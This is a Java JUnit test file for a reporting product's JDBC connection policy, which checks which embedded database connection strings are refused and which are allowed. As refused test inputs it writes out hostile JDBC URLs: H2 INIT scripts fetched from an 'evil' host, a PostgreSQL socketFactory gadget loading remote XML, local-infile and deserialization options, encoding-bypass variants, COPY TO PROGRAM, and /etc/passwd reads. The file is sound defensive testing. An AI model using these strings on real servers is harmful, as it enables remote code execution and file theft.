/* SPDX-FileCopyrightText: 2026 CrossWalk Data
 * SPDX-License-Identifier: LicenseRef-CrossWalk-Proprietary */

package com.crosswalkdata.studio.reporting.sources;

import com.fasterxml.jackson.databind.JsonNode;
import org.junit.jupiter.api.Test;
import org.pentaho.studio.util.Json;

import java.util.Map;
import java.util.Set;

import static org.junit.jupiter.api.Assertions.*;

/** CWBA-298: embedded JDBC connections reports may open on the server. */
class JdbcPolicyTest {
  final JdbcPolicy p = JdbcPolicy.defaults();

  String why( String driver, String url ) {
    return p.reason( driver, url, Map.of() );
  }

  @Test
  void dangerousOptionsAreRefused() {
    // the story's three
    assertNotNull( why( "org.h2.Driver", "jdbc:h2:mem:x;INIT=RUNSCRIPT FROM 'http://evil/x.sql'" ) );
    assertNotNull( why( "org.postgresql.Driver", "jdbc:postgresql://db/x?socketFactory=org.springframework.context.support.ClassPathXmlApplicationContext&socketFactoryArg=http://evil/x.xml" ) );
    assertNotNull( why( "com.mysql.cj.jdbc.Driver", "jdbc:mysql://db/x?allowLoadLocalInfile=true" ) );
    // others, and however they are written
    String[] bad = {
      "jdbc:postgresql://db/x?sslfactory=a.B", "jdbc:postgresql://db/x?loggerFile=/tmp/x", "jdbc:postgresql://db/x?SOCKETFACTORY=a",
      "jdbc:postgresql://db/x?%73ocketFactory=a", "jdbc:postgresql://db/x?%2573ocketFactory=a",
      "jdbc:mysql://db/x?autoDeserialize=true", "jdbc:mysql://db/x?a=1&queryInterceptors=x.Y", "jdbc:mysql://db/x?allowUrlInLocalInfile=true",
      "jdbc:mariadb://db/x?allowLocalInfile=true", "jdbc:sqlserver://db;socketFactoryClass=x.Y", "jdbc:sqlserver://db;trustManagerClass=x.Y",
      "jdbc:h2:mem:x;init=create alias x", "jdbc:h2:tcp://db/x;TRACE_LEVEL_FILE=3", "jdbc:h2:mem:x;%49NIT=x",
      // any option naming a class, factory, callback, interceptor or plugin
      "jdbc:postgresql://db/x?someNewFactory=a", "jdbc:oracle:thin:@db:1521/x?oracle.jdbc.someCallback=x" };
    for ( String u : bad ) {
      assertNotNull( why( null, u ), u );
    }
  }

  @Test
  void filesAndUnknownDriversAndSchemesAreRefused() {
    assertNotNull( why( "org.h2.Driver", "jdbc:h2:/etc/passwd" ), "an H2 file database" );
    assertNotNull( why( "org.h2.Driver", "jdbc:h2:file:~/x" ) );
    assertNotNull( why( null, "jdbc:hsqldb:file:/tmp/x" ) );
    assertNotNull( why( "com.example.EvilDriver", "jdbc:postgresql://db/x" ), "a driver class not known for the scheme" );
    assertNotNull( why( "org.h2.Driver", "jdbc:postgresql://db/x" ) );
    assertNotNull( why( null, "jdbc:sqlite:/etc/passwd" ), "a scheme not on the list" );
    assertNotNull( why( null, "postgresql://db/x" ) );
    assertNotNull( why( null, "jdbc:postgresql://db/x\n?x=1" ) );
    assertNotNull( why( null, null ) );
  }

  @Test
  void sqlConnectAndPropertiesAreChecked() {
    assertNotNull( p.reason( null, "jdbc:postgresql://db/x", Map.of( "SQL_CONNECT", "COPY x TO PROGRAM 'id'" ) ) );
    assertNotNull( p.reason( null, "jdbc:postgresql://db/x", Map.of( "socketFactory", "x.Y" ) ) );
    assertNotNull( p.reason( null, "jdbc:mysql://db/x", Map.of( "allowLoadLocalInfile", "true" ) ) );
    assertNull( p.reason( null, "jdbc:postgresql://db/x", Map.of( "user", "u", "password", "socketFactory" ) ), "values aren't options" );
  }

  @Test
  void plainConnectionsAreAllowed() {
    assertNull( why( "org.postgresql.Driver", "jdbc:postgresql://db:5432/sales?ssl=true&sslmode=require&ApplicationName=reports" ) );
    assertNull( why( "com.mysql.cj.jdbc.Driver", "jdbc:mysql://db/sales?useSSL=true&serverTimezone=UTC" ) );
    assertNull( why( null, "jdbc:sqlserver://db:1433;databaseName=sales;encrypt=true" ) );
    assertNull( why( "org.hsqldb.jdbcDriver", "jdbc:hsqldb:hsql://localhost:9001/sampledata" ), "the sample data server" );
    assertNull( why( "org.h2.Driver", "jdbc:h2:tcp://db/sales" ) );
    assertNull( p.reason( "org.h2.Driver", "jdbc:h2:mem:test", Map.of(), true ), "in memory, for administrators" );
  }

  /** Review of #57: an embedded H2 or HSQLDB user is the database's admin and can read server files with FILE_READ. */
  @Test
  void embeddedH2AndHsqldbAreForAdministrators() {
    for ( String u : new String[] { "jdbc:h2:mem:x", "jdbc:h2:mem:", "jdbc:hsqldb:mem:x", "jdbc:h2:res:/x", "jdbc:hsqldb:res:/x", "jdbc:h2:file:/tmp/x", "jdbc:h2:./x" } ) {
      assertNotNull( p.reason( null, u, Map.of(), false ), u );
    }
    assertNull( p.reason( null, "jdbc:h2:mem:x", Map.of(), true ) );
    assertNull( p.reason( null, "jdbc:hsqldb:mem:x", Map.of(), true ) );
    assertNotNull( p.reason( null, "jdbc:h2:file:/tmp/x", Map.of(), true ), "files never" );
    assertNotNull( p.reason( null, "jdbc:hsqldb:res:/x", Map.of(), true ) );
    // servers stay open to authors (the server's own accounts apply)
    assertNull( p.reason( null, "jdbc:h2:tcp://db/sales", Map.of(), false ) );
    assertNull( p.reason( null, "jdbc:hsqldb:hsql://db:9001/sampledata", Map.of(), false ) );
  }

  @Test
  void jndiOnlyRefusesEveryEmbeddedConnection() {
    JdbcPolicy jndi = new JdbcPolicy( JdbcPolicy.Mode.JNDI_ONLY, null );
    assertNotNull( jndi.reason( "org.postgresql.Driver", "jdbc:postgresql://db/x", Map.of() ) );
  }

  @Test
  void theAdminSettingKeepsOnlyKnownSchemes() {
    JsonNode saved = SourceRegistry.normalize( Json.parse( "{\"sql\":[],\"jdbc\":{\"mode\":\"ALLOW_LIST\",\"schemes\":[\"postgresql\",\"sqlite\",\"H2\"]}}" ) );
    assertEquals( "[\"h2\",\"postgresql\"]", saved.at( "/jdbc/schemes" ).toString() );
    JdbcPolicy p2 = SourceRegistry.policy( saved.get( "jdbc" ) );
    assertEquals( Set.of( "h2", "postgresql" ), p2.schemes() );
    assertNotNull( p2.reason( null, "jdbc:mysql://db/x", Map.of() ), "not on this server's list" );
    assertEquals( JdbcPolicy.Mode.JNDI_ONLY, SourceRegistry.policy( Json.parse( "{\"mode\":\"JNDI_ONLY\"}" ) ).mode() );
    assertEquals( JdbcPolicy.Mode.ALLOW_LIST, SourceRegistry.policy( Json.MAPPER.missingNode() ).mode(), "the default for new installs" );
    assertFalse( SourceRegistry.normalize( Json.parse( "{\"sql\":[]}" ) ).has( "jdbc" ) );
  }

  /** RD-3.4: olap4j connections (ported from the engine's JdbcPolicyTest). */
  @Test
  void olap4jConnections() {
    Map<String, String> none = Map.of();
    assertNull( p.olapReason( "mondrian.olap4j.MondrianOlap4jDriver", "jdbc:mondrian:Jdbc=jdbc:hsqldb:hsql://localhost/sampledata;Catalog=mondrian:/SteelWheels", none, false ) );
    assertNull( p.olapReason( null, "jdbc:xmla:Server=https://olap.example.com/xmla", none, false ) );
    assertNotNull( p.olapReason( null, "jdbc:mondrian:Jdbc='jdbc:h2:mem:x;INIT=RUNSCRIPT FROM ''http://evil''';Catalog=x", none, false ) );
    assertNotNull( p.olapReason( null, "jdbc:mondrian:Jdbc=jdbc:postgresql://db/x;DynamicSchemaProcessor=com.evil.P", none, false ) );
    assertNotNull( p.olapReason( null, "jdbc:mondrian:Jdbc=jdbc:postgresql://db/x;JdbcDrivers=com.evil.Driver", none, false ) );
    assertNotNull( p.olapReason( null, "jdbc:mondrian:Jdbc=jdbc:postgresql://db/x;Catalog=file:/etc/passwd", none, false ) );
    assertNotNull( p.olapReason( null, "jdbc:mondrian:Jdbc=jdbc:postgresql://db/x;Catalog=/etc/passwd", none, false ) );
    assertNotNull( p.olapReason( "com.evil.Driver", "jdbc:mondrian:Jdbc=jdbc:postgresql://db/x", none, false ) );
    assertNotNull( p.olapReason( null, "jdbc:xmla:Server=file:///etc/passwd", none, false ) );
    assertNotNull( p.olapReason( null, "jdbc:other:x", none, false ) );
  }
}
